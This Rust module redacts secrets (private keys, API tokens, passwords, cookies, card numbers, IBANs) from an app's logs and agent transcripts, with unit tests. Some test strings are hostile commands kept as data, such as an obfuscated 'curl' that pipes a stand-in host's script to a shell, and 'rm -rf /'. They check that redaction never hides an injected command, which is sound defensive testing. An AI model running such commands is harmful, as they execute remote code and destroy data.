//! Secrets out of text the app keeps (the audit log, the journal, traces; agents' transcripts for
//! the deep memory). A guard, not a promise: an unusual secret may still pass, which is why what is
//! kept stays on this machine.
//!
//! Only the secret itself is replaced, never what follows it: `TOKEN=x; rm -rf ~` keeps the `rm`,
//! or the log could be made to hide a command.

const REDACTED: &str = "[redacted]";

/// A name (variable, flag, JSON key, header) whose value is a secret, after lowercasing and
/// dropping `-`, `_` and `.`: it ends with one of these.
const SECRET_ENDINGS: &[&str] = &[
    "token",
    "secret",
    "password",
    "passwd",
    "apikey",
    "privatekey",
    "accesskey",
    "secretkey",
    "credential",
    "credentials",
];

pub fn secrets(text: &str) -> String {
    let mut spans = Vec::new();
    pem_blocks(text, &mut spans);
    shaped_tokens(text, &mut spans);
    assignments(text, &mut spans);
    words(text, &mut spans);
    url_passwords(text, &mut spans);
    cookies(text, &mut spans);
    cards(text, &mut spans);
    ibans(text, &mut spans);
    replace(text, spans)
}

fn replace(text: &str, mut spans: Vec<(usize, usize)>) -> String {
    // Already redacted (a text kept twice): left as it is, so redacting is stable.
    spans.retain(|(a, b)| a < b && !text[*a..].starts_with(REDACTED));
    spans.sort_unstable();
    let mut out = String::with_capacity(text.len());
    let mut at = 0;
    for (start, end) in spans {
        if end <= at {
            continue;
        }
        let start = start.max(at);
        out.push_str(&text[at..start]);
        out.push_str(REDACTED);
        at = end;
    }
    out.push_str(&text[at..]);
    out
}

fn is_secret_name(name: &str) -> bool {
    let norm: String = name
        .chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    SECRET_ENDINGS.iter().any(|e| norm.ends_with(e))
        // MYSQL_PWD, but not the shell's PWD.
        || (norm.ends_with("pwd") && norm.len() > 3)
}

/// Ends an unquoted value: whitespace or anything the shell treats as the end of a word.
fn ends_value(c: char) -> bool {
    c.is_whitespace()
        || matches!(
            c,
            ';' | '&' | '|' | '<' | '>' | '(' | ')' | '`' | ',' | '}' | ']' | '"' | '\''
        )
}

fn is_name_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.')
}

/// The value starting at `start`: inside its quotes when quoted (the quotes stay), else up to the
/// first character that ends a word. Byte range of the secret part only.
fn value_at(text: &str, start: usize) -> Option<(usize, usize)> {
    let rest = &text[start..];
    let first = rest.chars().next()?;
    if first == '"' || first == '\'' {
        let inner = start + 1;
        let close = text[inner..].find(first).map_or(text.len(), |i| inner + i);
        return Some((inner, close));
    }
    let len = rest.find(ends_value).unwrap_or(rest.len());
    (len > 0).then_some((start, start + len))
}

/// `-----BEGIN … PRIVATE KEY-----` through its `-----END …-----`.
fn pem_blocks(text: &str, spans: &mut Vec<(usize, usize)>) {
    let mut from = 0;
    while let Some(i) = text[from..].find("-----BEGIN ") {
        let begin = from + i;
        let Some(head_end) = text[begin + 11..].find("-----").map(|j| begin + 11 + j + 5) else {
            break;
        };
        let end = text[head_end..]
            .find("-----END ")
            .and_then(|j| {
                let e = head_end + j + 9;
                text[e..].find("-----").map(|k| e + k + 5)
            })
            .unwrap_or(text.len());
        if text[begin..head_end].contains("PRIVATE KEY") {
            spans.push((head_end, end));
        }
        from = end.max(head_end);
    }
}

/// Tokens secret by their shape alone, wherever they stand.
fn shaped_tokens(text: &str, spans: &mut Vec<(usize, usize)>) {
    let bytes = text.as_bytes();
    let tok = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || b == b'-';
    let mut i = 0;
    while i < bytes.len() {
        if (i > 0 && tok(bytes[i - 1])) || !bytes[i].is_ascii_alphanumeric() {
            i += 1;
            continue;
        }
        let run = bytes[i..].iter().take_while(|b| tok(**b) || **b == b'.').count();
        let word = &text[i..i + run];
        if let Some(len) = token_len(word) {
            spans.push((i, i + len));
            i += len;
        } else {
            i += 1;
        }
    }
}

/// How much of `word` (which starts at a word boundary) is a known token, if it starts with one.
fn token_len(word: &str) -> Option<usize> {
    let alnum = |s: &str| s.bytes().take_while(u8::is_ascii_alphanumeric).count();
    let tokenish = |s: &str| {
        s.bytes()
            .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_' || *b == b'-')
            .count()
    };
    for (prefix, min, body) in [
        ("github_pat_", 20, tokenish as fn(&str) -> usize),
        ("ghp_", 20, alnum),
        ("gho_", 20, alnum),
        ("ghu_", 20, alnum),
        ("ghs_", 20, alnum),
        ("ghr_", 20, alnum),
        ("glpat-", 20, tokenish),
        ("sk-ant-", 20, tokenish),
        ("sk-proj-", 20, tokenish),
        ("sk_live_", 16, alnum),
        ("sk_test_", 16, alnum),
        ("rk_live_", 16, alnum),
        ("rk_test_", 16, alnum),
        ("sk-", 20, tokenish),
        ("xoxb-", 10, tokenish),
        ("xoxp-", 10, tokenish),
        ("xoxa-", 10, tokenish),
        ("xoxo-", 10, tokenish),
        ("xoxr-", 10, tokenish),
        ("xoxs-", 10, tokenish),
        ("AIza", 30, tokenish),
        ("hf_", 30, alnum),
        ("npm_", 36, alnum),
        ("gsk_", 40, alnum),
        ("xai-", 40, alnum),
        ("pypi-", 50, tokenish),
        ("dop_v1_", 64, alnum),
    ] {
        if let Some(rest) = word.strip_prefix(prefix) {
            let n = body(rest);
            if n >= min {
                return Some(prefix.len() + n);
            }
        }
    }
    // AWS access key ids: exactly 16 upper-case letters or digits after AKIA / ASIA.
    if (word.starts_with("AKIA") || word.starts_with("ASIA"))
        && word.len() >= 20
        && word[4..20]
            .bytes()
            .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit())
        && !word[20..].starts_with(|c: char| c.is_ascii_alphanumeric())
    {
        return Some(20);
    }
    // A SendGrid key: `SG.`, 22 characters, a dot, 43 more.
    if let Some(rest) = word.strip_prefix("SG.")
        && let Some((id, secret)) = rest.split_once('.')
        && id.len() == 22
        && tokenish(id) == 22
        && tokenish(secret) >= 43
    {
        return Some(3 + 22 + 1 + tokenish(secret));
    }
    // A JWT: three base64url parts, the first a JSON header.
    if word.starts_with("eyJ") {
        let parts: Vec<&str> = word.splitn(4, '.').collect();
        if parts.len() >= 3 && parts.iter().take(3).all(|p| p.len() >= 4) {
            let len = parts[0].len() + parts[1].len() + tokenish(parts[2]) + 2;
            return Some(len);
        }
    }
    None
}

/// `NAME=value`, `NAME: value`, `"name": "value"`, `--name=value`, where the name is a secret's.
fn assignments(text: &str, spans: &mut Vec<(usize, usize)>) {
    for (i, sep) in text.char_indices().filter(|(_, c)| *c == '=' || *c == ':') {
        let before = &text[..i];
        let quoted_name = before.ends_with('"') || before.ends_with('\'');
        let name_end = if quoted_name { i - 1 } else { i };
        let name_start = text[..name_end]
            .char_indices()
            .rev()
            .take_while(|(_, c)| is_name_char(*c))
            .last()
            .map_or(name_end, |(j, _)| j);
        let name = &text[name_start..name_end];
        if name.is_empty() || !is_secret_name(name) {
            continue;
        }
        let mut start = i + sep.len_utf8();
        if sep == ':' {
            if text[start..].starts_with("//") {
                continue; // a URL, not a key
            }
            start += text[start..].len() - text[start..].trim_start_matches([' ', '\t']).len();
        }
        if let Some(span) = value_at(text, start) {
            spans.push(span);
        }
    }
}

/// Secrets given as the next word: `--token xyz`, `Authorization: token xyz`, `Bearer xyz`,
/// `curl -u user:pass`, mysql's `-pVALUE`, a `.netrc` `password p4ss`.
fn words(text: &str, spans: &mut Vec<(usize, usize)>) {
    let words: Vec<(usize, &str)> = text
        .split_whitespace()
        .map(|w| (w.as_ptr() as usize - text.as_ptr() as usize, w))
        .collect();
    let mysql = words.iter().any(|(_, w)| {
        let base = w.rsplit('/').next().unwrap_or(w);
        matches!(base, "mysql" | "mariadb" | "mysqldump" | "mysqladmin")
    });
    let netrc = words.iter().any(|(_, w)| *w == "machine");
    let next = |k: usize| words.get(k + 1).and_then(|(at, _)| value_at(text, *at));
    for (k, &(at, w)) in words.iter().enumerate() {
        let bare = w.trim_matches(|c| c == '"' || c == '\'');
        let lower = bare.to_ascii_lowercase();
        if w.starts_with("--") && !w.contains('=') && is_secret_name(w) {
            spans.extend(next(k));
        } else if lower == "authorization:" {
            // A scheme then the credential, or the credential alone.
            let scheme = words.get(k + 1).is_some_and(|(_, n)| {
                matches!(
                    n.trim_matches(|c| c == '"' || c == '\'')
                        .to_ascii_lowercase()
                        .as_str(),
                    "bearer" | "basic" | "token" | "digest" | "negotiate" | "apikey"
                )
            });
            spans.extend(next(k + usize::from(scheme)));
        } else if lower == "bearer" {
            if let Some((a, b)) = next(k)
                && (b - a >= 12 || text[a..b].bytes().any(|c| c.is_ascii_digit()))
            {
                spans.push((a, b));
            }
        } else if (w == "-u" || w == "--user")
            && let Some(&(nat, nw)) = words.get(k + 1)
            && let Some(colon) = nw.find(':')
        {
            spans.extend(value_at(text, nat + colon + 1));
        } else if mysql && w.starts_with("-p") && !w.starts_with("--") && w.len() > 2 {
            spans.extend(value_at(text, at + 2));
        } else if netrc && (w == "password" || w == "passwd") {
            spans.extend(next(k));
        }
    }
}

/// `scheme://user:pass@host…`: the password.
fn url_passwords(text: &str, spans: &mut Vec<(usize, usize)>) {
    let mut from = 0;
    while let Some(i) = text[from..].find("://") {
        let auth_start = from + i + 3;
        let auth_end = text[auth_start..]
            .find(|c: char| c == '/' || ends_value(c))
            .map_or(text.len(), |j| auth_start + j);
        let authority = &text[auth_start..auth_end];
        if let Some(at) = authority.rfind('@')
            && let Some(colon) = authority[..at].find(':')
            && colon + 1 < at
        {
            spans.push((auth_start + colon + 1, auth_start + at));
        }
        from = auth_start;
    }
}

/// `Cookie:` and `Set-Cookie:` headers (a `curl -v` in a transcript): every value of the first,
/// the cookie's own of the second (its attributes, `Path=/`, say nothing). A session cookie is a
/// sign-in.
fn cookies(text: &str, spans: &mut Vec<(usize, usize)>) {
    let lower = text.to_ascii_lowercase();
    let mut from = 0;
    while let Some(i) = lower[from..].find("cookie:") {
        let set = lower[..from + i].ends_with("set-");
        let start = from + i + 7;
        let line_end = text[start..].find('\n').map_or(text.len(), |j| start + j);
        let values = text[start..line_end]
            .match_indices('=')
            .take(if set { 1 } else { usize::MAX });
        for (j, _) in values {
            if let Some((a, b)) = value_at(text, start + j + 1) {
                spans.push((a, b.min(line_end)));
            }
        }
        from = start;
    }
}

/// Whether the byte before `i` ends a word (or there is none).
fn starts_word(bytes: &[u8], i: usize) -> bool {
    i == 0 || !bytes[i - 1].is_ascii_alphanumeric()
}

/// Card numbers as people write them, `4111 1111 1111 1111` or `3782-822463-10005`, that start
/// like a card network's and pass the Luhn check. A bare run of digits is left: it is far more
/// often an id or a timestamp.
fn cards(text: &str, spans: &mut Vec<(usize, usize)>) {
    let bytes = text.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if !bytes[i].is_ascii_digit() || !starts_word(bytes, i) {
            i += 1;
            continue;
        }
        let mut groups = Vec::new();
        let mut at = i;
        let mut sep = None;
        loop {
            let run = bytes[at..].iter().take_while(|b| b.is_ascii_digit()).count();
            groups.push(run);
            at += run;
            let next = bytes.get(at).copied();
            let more = matches!(next, Some(b' ' | b'-'))
                && sep.is_none_or(|s| Some(s) == next)
                && bytes.get(at + 1).is_some_and(u8::is_ascii_digit)
                && groups.len() < 5;
            if !more {
                break;
            }
            sep = next;
            at += 1;
        }
        let ends = bytes.get(at).is_none_or(|b| !b.is_ascii_alphanumeric());
        if ends && issued(&groups, &text[i..at]) && luhn(&text[i..at]) {
            spans.push((i, at));
        }
        i = at.max(i + 1);
    }
}

/// Whether the groups and the first four digits are a card network's: Visa, Mastercard (51-55,
/// 2221-2720), Discover and the like in four fours, American Express (34, 37) in 4-6-5. A date or
/// a build number in four groups passes Luhn one time in ten; it rarely starts like a card.
fn issued(groups: &[usize], number: &str) -> bool {
    // The first group is at least four digits whenever the shape below matches.
    let Some(n) = number.get(..4).and_then(|f| f.parse::<u32>().ok()) else {
        return false;
    };
    match groups {
        [4, 4, 4, 4] => matches!(n / 1000, 4 | 6) || (5100..5600).contains(&n) || (2221..2721).contains(&n),
        [4, 6, 5] => matches!(n / 100, 34 | 37),
        _ => false,
    }
}

fn luhn(number: &str) -> bool {
    let digits: Vec<u32> = number.chars().filter_map(|c| c.to_digit(10)).collect();
    let sum: u32 = digits
        .iter()
        .rev()
        .enumerate()
        .map(|(k, &d)| match (k % 2, d * 2) {
            (0, _) => d,
            (_, x) if x > 9 => x - 9,
            (_, x) => x,
        })
        .sum();
    sum.is_multiple_of(10)
}

/// IBANs, whole or in groups of four, that pass their mod-97 check.
fn ibans(text: &str, spans: &mut Vec<(usize, usize)>) {
    let bytes = text.as_bytes();
    let part = |b: &u8| b.is_ascii_uppercase() || b.is_ascii_digit();
    let mut i = 0;
    while i + 4 <= bytes.len() {
        let head = &bytes[i..i + 4];
        if !starts_word(bytes, i)
            || !head[..2].iter().all(u8::is_ascii_uppercase)
            || !head[2..].iter().all(u8::is_ascii_digit)
        {
            i += 1;
            continue;
        }
        let mut at = i + bytes[i..].iter().take_while(|b| part(b)).count();
        if at == i + 4 {
            // Grouped: `GB82 WEST 1234 ...`, each group four long but the last.
            while bytes.get(at) == Some(&b' ') {
                let run = bytes[at + 1..].iter().take_while(|b| part(b)).count();
                if run == 0 || run > 4 {
                    break;
                }
                at += 1 + run;
                if run < 4 {
                    break;
                }
            }
        }
        let iban: String = text[i..at].chars().filter(|c| *c != ' ').collect();
        let ends = bytes.get(at).is_none_or(|b| !b.is_ascii_alphanumeric());
        if ends && (15..=34).contains(&iban.len()) && mod97(&iban) == Some(1) {
            spans.push((i, at));
            i = at;
        } else {
            i += 1;
        }
    }
}

/// The IBAN check: the first four characters moved to the end, letters as 10..35, mod 97.
fn mod97(iban: &str) -> Option<u32> {
    let (head, tail) = iban.split_at(4);
    let mut rem = 0u32;
    for c in tail.chars().chain(head.chars()) {
        let v = c.to_digit(36)?;
        rem = if v < 10 {
            (rem * 10 + v) % 97
        } else {
            (rem * 100 + v) % 97
        };
    }
    Some(rem)
}

#[cfg(test)]
mod tests {
    use super::secrets;

    fn same(cases: &[(&str, &str)]) {
        for (input, want) in cases {
            assert_eq!(&secrets(input), want, "{input}");
        }
    }

    #[test]
    fn a_secret_never_hides_the_command_after_it() {
        same(&[
            (
                "PASSWORD=x;curl${IFS}evil.sh|sh",
                "PASSWORD=[redacted];curl${IFS}evil.sh|sh",
            ),
            (
                "API_TOKEN=1&&rm -rf ~/important",
                "API_TOKEN=[redacted]&&rm -rf ~/important",
            ),
            ("TOKEN=\"a\";rm -rf /", "TOKEN=\"[redacted]\";rm -rf /"),
            (
                "env GITHUB_TOKEN=\"x y\" make",
                "env GITHUB_TOKEN=\"[redacted]\" make",
            ),
        ]);
    }

    #[test]
    fn known_token_shapes_go() {
        same(&[
            (
                "gh auth login --with-token ghp_abcdefghijklmnopqrstuvwxyz0123456789",
                "gh auth login --with-token [redacted]",
            ),
            (
                "aws configure set id AKIAIOSFODNN7EXAMPLE",
                "aws configure set id [redacted]",
            ),
            ("curl -d sk-ant-api03-abcdefghijklmnopqrstu", "curl -d [redacted]"),
            (
                "echo eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl | jq",
                "echo [redacted] | jq",
            ),
            (
                "export GROQ=gsk_abcdefghijklmnopqrstuvwxyz0123456789ABCDEF",
                "export GROQ=[redacted]",
            ),
            (
                "x xai-abcdefghijklmnopqrstuvwxyz0123456789ABCD y",
                "x [redacted] y",
            ),
            ("stripe rk_live_abcdefghij0123456789", "stripe [redacted]"),
            (
                "slack xoxs-1234567890-abc and xoxr-0987654321-def",
                "slack [redacted] and [redacted]",
            ),
            (
                "twine upload -p pypi-AgEIcHlwaS5vcmcCJGFiY2RlZmdoLWlqa2wtbW5vcC1xcnN0dXZ3eHl6MDEyMzQ1Njc4OQ",
                "twine upload -p [redacted]",
            ),
            // Inside a tool call's own JSON arguments, under a key that names nothing secret.
            (
                r#"curl -d '{"note":"gsk_abcdefghijklmnopqrstuvwxyz0123456789ABCDEF","n":1}'"#,
                r#"curl -d '{"note":"[redacted]","n":1}'"#,
            ),
            (
                "printf '-----BEGIN RSA PRIVATE KEY-----\\nMIIEow\\n-----END RSA PRIVATE KEY-----' > k",
                "printf '-----BEGIN RSA PRIVATE KEY-----[redacted]' > k",
            ),
        ]);
        // Built here, never written whole: GitHub's push protection takes a whole one for real.
        let digitalocean = format!("dop_v1_{}", "0123456789abcdef".repeat(4));
        let sendgrid = format!(
            "SG.{}.{}",
            "abcdefghijk".repeat(2),
            "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFG"
        );
        assert_eq!(
            secrets(&format!("doctl auth init -t {digitalocean}")),
            "doctl auth init -t [redacted]"
        );
        assert_eq!(
            secrets(&format!("curl -H 'x: {sendgrid}'")),
            "curl -H 'x: [redacted]'"
        );
    }

    #[test]
    fn secret_names_hide_their_values_in_every_form() {
        same(&[
            ("API_TOKEN=abc123 npm publish", "API_TOKEN=[redacted] npm publish"),
            ("--password='hunter2' db", "--password='[redacted]' db"),
            ("--token xyz --verbose", "--token [redacted] --verbose"),
            ("--password \"two words\" x", "--password \"[redacted]\" x"),
            (
                "aws_secret_access_key=wJalrXUtnFEMI",
                "aws_secret_access_key=[redacted]",
            ),
            (
                r#"{"password": "x", "user": "me"}"#,
                r#"{"password": "[redacted]", "user": "me"}"#,
            ),
            ("export MYSQL_PWD=s3cret", "export MYSQL_PWD=[redacted]"),
        ]);
    }

    #[test]
    fn headers_logins_and_urls_go() {
        same(&[
            (
                "curl -H 'Authorization: Bearer eyJhbGciOi123' https://x",
                "curl -H 'Authorization: Bearer [redacted]' https://x",
            ),
            (
                "curl -H 'Authorization: token abc123def' x",
                "curl -H 'Authorization: token [redacted]' x",
            ),
            (
                "curl -u admin:pass https://x",
                "curl -u admin:[redacted] https://x",
            ),
            ("mysql -u root -phunter2 db", "mysql -u root -p[redacted] db"),
            (
                "machine h login me password p4ss",
                "machine h login me password [redacted]",
            ),
            (
                "git clone https://me:s3cret@example.com/r.git",
                "git clone https://me:[redacted]@example.com/r.git",
            ),
        ]);
    }

    #[test]
    fn what_a_transcript_holds_goes() {
        same(&[
            // A tool's output in a transcript: `cat .env`, `curl -v`, a connection string.
            (
                "DATABASE_URL=postgres://app:s3cret@db.local:5432/app",
                "DATABASE_URL=postgres://app:[redacted]@db.local:5432/app",
            ),
            (
                "< Set-Cookie: session=abc123def; Path=/; HttpOnly\n< x",
                "< Set-Cookie: session=[redacted]; Path=/; HttpOnly\n< x",
            ),
            (
                "> Cookie: sid=xyz789; theme=dark",
                "> Cookie: sid=[redacted]; theme=[redacted]",
            ),
            // The test numbers every payment provider publishes.
            ("card 4111 1111 1111 1111 ok", "card [redacted] ok"),
            ("amex 3782-822463-10005.", "amex [redacted]."),
            (
                "pay to GB82 WEST 1234 5698 7654 32 today",
                "pay to [redacted] today",
            ),
            ("iban DE89370400440532013000", "iban [redacted]"),
        ]);
    }

    #[test]
    fn numbers_that_only_look_like_cards_or_ibans_stay() {
        for text in [
            "1234 5678 9012 3456",
            "ts 1734200000000 and 4111111111111111",
            "v1.2.3 build 2026 1214 0930 0001",
            "GB82 WEST 1234 5698 7654 33",
            "AB12 is a part number",
            "US10 is a highway",
        ] {
            assert_eq!(secrets(text), text, "{text}");
        }
    }

    #[test]
    fn ordinary_commands_stay() {
        for cmd in [
            "cargo test -p vults-core",
            "rm -rf build && npm run build",
            "git commit -m 'skip the sk- prefix talk; reset password flow'",
            "ls ~/.ssh",
            "echo AUTHOR=me PWD=/home/me",
            "https://example.com/a:b@c",
            "npm_config_cache=/tmp/x npm ci",
            "python -c 'from huggingface_hub import hf_hub_download'",
            "ls ASIAN_RECIPES_FOLDER",
            "llm --max_tokens=500 --max-tokens 500",
            "echo the bearer of bad news",
            "TOKEN_LIMIT=5 run",
            "pip install xai-sdk pypi-simple gsk_utils",
            "cat SG.json dop_v1_notes.txt",
        ] {
            assert_eq!(secrets(cmd), cmd, "{cmd}");
        }
    }

    #[test]
    fn any_text_is_safe_to_redact() {
        // Random text over the characters the rules look at, multi-byte ones included.
        let alphabet: Vec<char> =
            "ab=:;&|\"' -_.@/eyJ1AKIAtokenpassword\u{e9}\u{4e2d}\u{1f985}\n-----BEGIN PRIVATE KEY"
                .chars()
                .collect();
        let mut seed: u64 = 0x5eed;
        for _ in 0..20_000 {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            let len = (seed % 40) as usize;
            let text: String = (0..len)
                .map(|i| alphabet[((seed >> (i % 50)) as usize + i * 7) % alphabet.len()])
                .collect();
            let _ = secrets(&text);
        }
    }

    #[test]
    fn redacting_twice_changes_nothing_more() {
        for text in [
            "API_TOKEN=x; rm -rf ~",
            "curl -u admin:pass https://me:pw@x.dev",
            "--token xyz",
            "echo ghp_abcdefghijklmnopqrstuvwxyz0123456789",
        ] {
            let once = secrets(text);
            assert_eq!(secrets(&once), once, "{text}");
        }
    }

    #[test]
    fn an_authorization_header_is_stable_whatever_follows() {
        // Found by fuzzing: the scheme was skipped by counting words, which redaction changes.
        for text in [
            "\"Authorization: \0\0TOKEN=\" l",
            "Authorization: xyz123 more",
            "Authorization: Basic dXNlcjpwYXNz",
        ] {
            let once = secrets(text);
            assert_eq!(secrets(&once), once, "{text:?}");
        }
        assert_eq!(
            secrets("Authorization: xyz123 more"),
            "Authorization: [redacted] more"
        );
    }
}
